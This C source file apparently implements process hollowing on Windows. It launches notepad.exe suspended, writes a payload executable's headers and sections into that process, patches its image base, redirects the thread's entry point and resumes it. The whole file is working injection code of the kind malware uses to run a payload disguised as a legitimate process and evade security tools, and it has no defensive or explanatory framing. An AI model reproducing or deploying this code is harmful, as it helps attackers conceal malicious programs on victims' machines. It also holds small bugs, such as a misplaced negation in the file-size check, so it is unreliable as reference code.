#include "ProcessHollowing.h"

BOOLEAN
CreateSuspendedProcess
(
	_In_ LPCWSTR TargetProcessPath,
	_Out_ HANDLE* ProcessHandle,
	_Out_ HANDLE* ThreadHandle
)
{

	STARTUPINFOW		si = { 0 };
	PROCESS_INFORMATION pi = { 0 };

	RtlSecureZeroMemory(&si, sizeof(STARTUPINFOW));
	RtlSecureZeroMemory(&pi, sizeof(PROCESS_INFORMATION));
	si.cb = sizeof(STARTUPINFOW);

	if (!CreateProcessW(TargetProcessPath, NULL, NULL, NULL, FALSE, CREATE_SUSPENDED, NULL, NULL, &si, &pi))
	{
		PRINT_ERROR("CreateProcessW");
		return FALSE;
	}

	*ProcessHandle = pi.hProcess;
	*ThreadHandle = pi.hThread;

	return TRUE;

}

BOOLEAN
ReadTargetFileW
(
	_In_ LPCWSTR TargetProcess,
	_Out_ LPVOID* FileBuffer
)
{

	BOOL	State				= TRUE;
	HANDLE	FileHandle			= NULL;
	DWORD	NumberOfBytesRead	= 0;

	if ((FileHandle = CreateFileW(TargetProcess, GENERIC_READ, 0, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL)) == INVALID_HANDLE_VALUE)
	{
		PRINT_ERROR("CreateFileA");
		State = FALSE; goto _END_FUNC;
	}

	if (!(NumberOfBytesRead = GetFileSize(FileHandle, NULL)) == INVALID_FILE_SIZE)
	{
		PRINT_ERROR("GetFileSize");
		State = FALSE; goto _END_FUNC;
	}

	if ((*FileBuffer = HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, NumberOfBytesRead)) == NULL)
	{
		PRINT_ERROR("HeapAlloc");
		State = FALSE; goto _END_FUNC;
	}

	if (!ReadFile(FileHandle, *FileBuffer, NumberOfBytesRead, &NumberOfBytesRead, NULL))
	{
		PRINT_ERROR("ReadFile");
		State = FALSE; goto _END_FUNC;
	}

_END_FUNC:

	if (FileHandle != NULL && FileHandle != INVALID_HANDLE_VALUE)
		CloseHandle(FileHandle);

	return State;

}

BOOLEAN
ChangeMemoryProtection
(
	_In_ HANDLE ProcessHandle,
	_In_ PVOID TargetBaseAddress,
	_In_ PIMAGE_NT_HEADERS pImgNt
)
{


	PIMAGE_SECTION_HEADER pImgSec = IMAGE_FIRST_SECTION(pImgNt);

	for (int i = 0; i < pImgNt->FileHeader.NumberOfSections; i++)
	{

		ULONG ulProtection = 0;
		ULONG ulOldProt = 0;

		if (pImgSec[i].Characteristics & IMAGE_SCN_MEM_EXECUTE)
			ulProtection = PAGE_EXECUTE;

		if (pImgSec[i].Characteristics & IMAGE_SCN_MEM_READ)
			ulProtection = PAGE_READONLY;

		if (pImgSec[i].Characteristics & IMAGE_SCN_MEM_WRITE)
			ulProtection = PAGE_WRITECOPY;

		if ((pImgSec[i].Characteristics & IMAGE_SCN_MEM_READ) && (pImgSec[i].Characteristics & IMAGE_SCN_MEM_WRITE))
			ulProtection = PAGE_READWRITE;

		if ((pImgSec[i].Characteristics & IMAGE_SCN_MEM_EXECUTE) && (pImgSec[i].Characteristics & IMAGE_SCN_MEM_WRITE))
			ulProtection = PAGE_EXECUTE_WRITECOPY;

		if ((pImgSec[i].Characteristics & IMAGE_SCN_MEM_EXECUTE) && (pImgSec[i].Characteristics & IMAGE_SCN_MEM_READ))
			ulProtection = PAGE_EXECUTE_READ;

		if ((pImgSec[i].Characteristics & IMAGE_SCN_MEM_EXECUTE) && (pImgSec[i].Characteristics & IMAGE_SCN_MEM_WRITE) && (pImgSec[i].Characteristics & IMAGE_SCN_MEM_READ))
			ulProtection = PAGE_EXECUTE_READWRITE;

		PVOID BaseAddress = (((PBYTE)TargetBaseAddress + pImgSec[i].VirtualAddress));
		SIZE_T Size = pImgSec[i].SizeOfRawData;

		if (!VirtualProtectEx(ProcessHandle, BaseAddress, Size, ulProtection, &ulOldProt))
		{
			PRINT_ERROR("VirtualProtectEx");
			return FALSE;
		}

	}

	return TRUE;

}

BOOLEAN
PerformHollowExecution
(
	_In_ LPVOID TargetPayloadBuffer
)
{

	BOOL					State					= TRUE;

	PIMAGE_NT_HEADERS64		pImageNtHeader			= NULL;
	PIMAGE_SECTION_HEADER	pImageSectionHeader		= NULL;

	DWORD					OldProtection			= 0;
	SIZE_T					NumberOfBytesWritten	= 0;

	HANDLE					ProcessHandle			= NULL;
	HANDLE					ThreadHandle			= NULL;
	PVOID					PayloadBuffer			= NULL;
	PVOID					SectionBaseAddress		= NULL;
	PVOID					SectionBuffer			= NULL;

	CONTEXT					ThreadContext			= { .ContextFlags = CONTEXT_ALL };

	if (!CreateSuspendedProcess(L"C:\\Windows\\System32\\notepad.exe", &ProcessHandle, &ThreadHandle))
	{
		PRINT_ERROR("CreateSuspendedProcess");
		State = FALSE; goto _END_FUNC;
	}

	pImageNtHeader			= (PIMAGE_NT_HEADERS64)((ULONG_PTR)TargetPayloadBuffer + ((PIMAGE_DOS_HEADER)TargetPayloadBuffer)->e_lfanew);
	pImageSectionHeader		= IMAGE_FIRST_SECTION(pImageNtHeader);

	if ((PayloadBuffer = VirtualAllocEx(ProcessHandle, (LPVOID)pImageNtHeader->OptionalHeader.ImageBase, (SIZE_T)pImageNtHeader->OptionalHeader.SizeOfImage, (MEM_COMMIT | MEM_RESERVE), PAGE_READWRITE)) == NULL)
	{
		PRINT_ERROR("VirtualAllocEx");
		State = FALSE; goto _END_FUNC;
	}

	if (PayloadBuffer != (LPVOID)pImageNtHeader->OptionalHeader.ImageBase)
		return FALSE;

	OKAY("[0x%p] Image Base Successfully Matched Payload Buffer!", PayloadBuffer);

	if (!WriteProcessMemory(ProcessHandle, PayloadBuffer, TargetPayloadBuffer, pImageNtHeader->OptionalHeader.SizeOfHeaders, &NumberOfBytesWritten))
	{
		PRINT_ERROR("WriteProcessMemory");
		State = FALSE; goto _END_FUNC;
	}

	INFO("Successfully Wrote %zu Bytes to Process Memory!", NumberOfBytesWritten);

	for (DWORD i = 0; i < pImageNtHeader->FileHeader.NumberOfSections; i++)
	{

		SectionBaseAddress	= (PVOID)((ULONG_PTR)PayloadBuffer			+ pImageSectionHeader[i].VirtualAddress);
		SectionBuffer		= (PVOID)((ULONG_PTR)TargetPayloadBuffer	+ pImageSectionHeader[i].PointerToRawData);

		if (!WriteProcessMemory(ProcessHandle, SectionBaseAddress, SectionBuffer, pImageSectionHeader[i].SizeOfRawData, &NumberOfBytesWritten))
		{
			PRINT_ERROR("WriteProcessMemory");
			State = FALSE; goto _END_FUNC;
		}

	}

	if (!GetThreadContext(ThreadHandle, &ThreadContext))
	{
		PRINT_ERROR("GetThreadContext");
		State = FALSE; goto _END_FUNC;
	}

	INFO("[0x%p] Thread Context", ThreadContext);

	if (!WriteProcessMemory(ProcessHandle, (PVOID)(ThreadContext.Rdx + 0x10), &PayloadBuffer, sizeof(PVOID), &NumberOfBytesWritten))
	{
		PRINT_ERROR("WriteProcessMemory");
		State = FALSE; goto _END_FUNC;
	}

	INFO("[RCX] --> [0x%p]", (PVOID)ThreadContext.Rcx);

	if (!ChangeMemoryProtection(ProcessHandle, PayloadBuffer, pImageNtHeader))
	{
		PRINT_ERROR("ChangeMemoryProtection");
		State = FALSE; goto _END_FUNC;
	}

	ThreadContext.Rcx = (DWORD64)((PBYTE)PayloadBuffer + pImageNtHeader->OptionalHeader.AddressOfEntryPoint);

	if (!SetThreadContext(ThreadHandle, &ThreadContext))
	{
		PRINT_ERROR("SetThreadContext");
		State = FALSE; goto _END_FUNC;
	}

	INFO("Waiting...");

	ResumeThread(ThreadHandle);
	WaitForSingleObject(ThreadHandle, INFINITE);

	OKAY("Done!");

_END_FUNC:

	if (ThreadHandle != NULL && ThreadHandle != INVALID_HANDLE_VALUE)
		CloseHandle(ThreadHandle);

	if (ProcessHandle != NULL && ProcessHandle != INVALID_HANDLE_VALUE)
		CloseHandle(ProcessHandle);

	if (PayloadBuffer != NULL)
		VirtualFree(PayloadBuffer, 0, MEM_RELEASE);

	return State;

}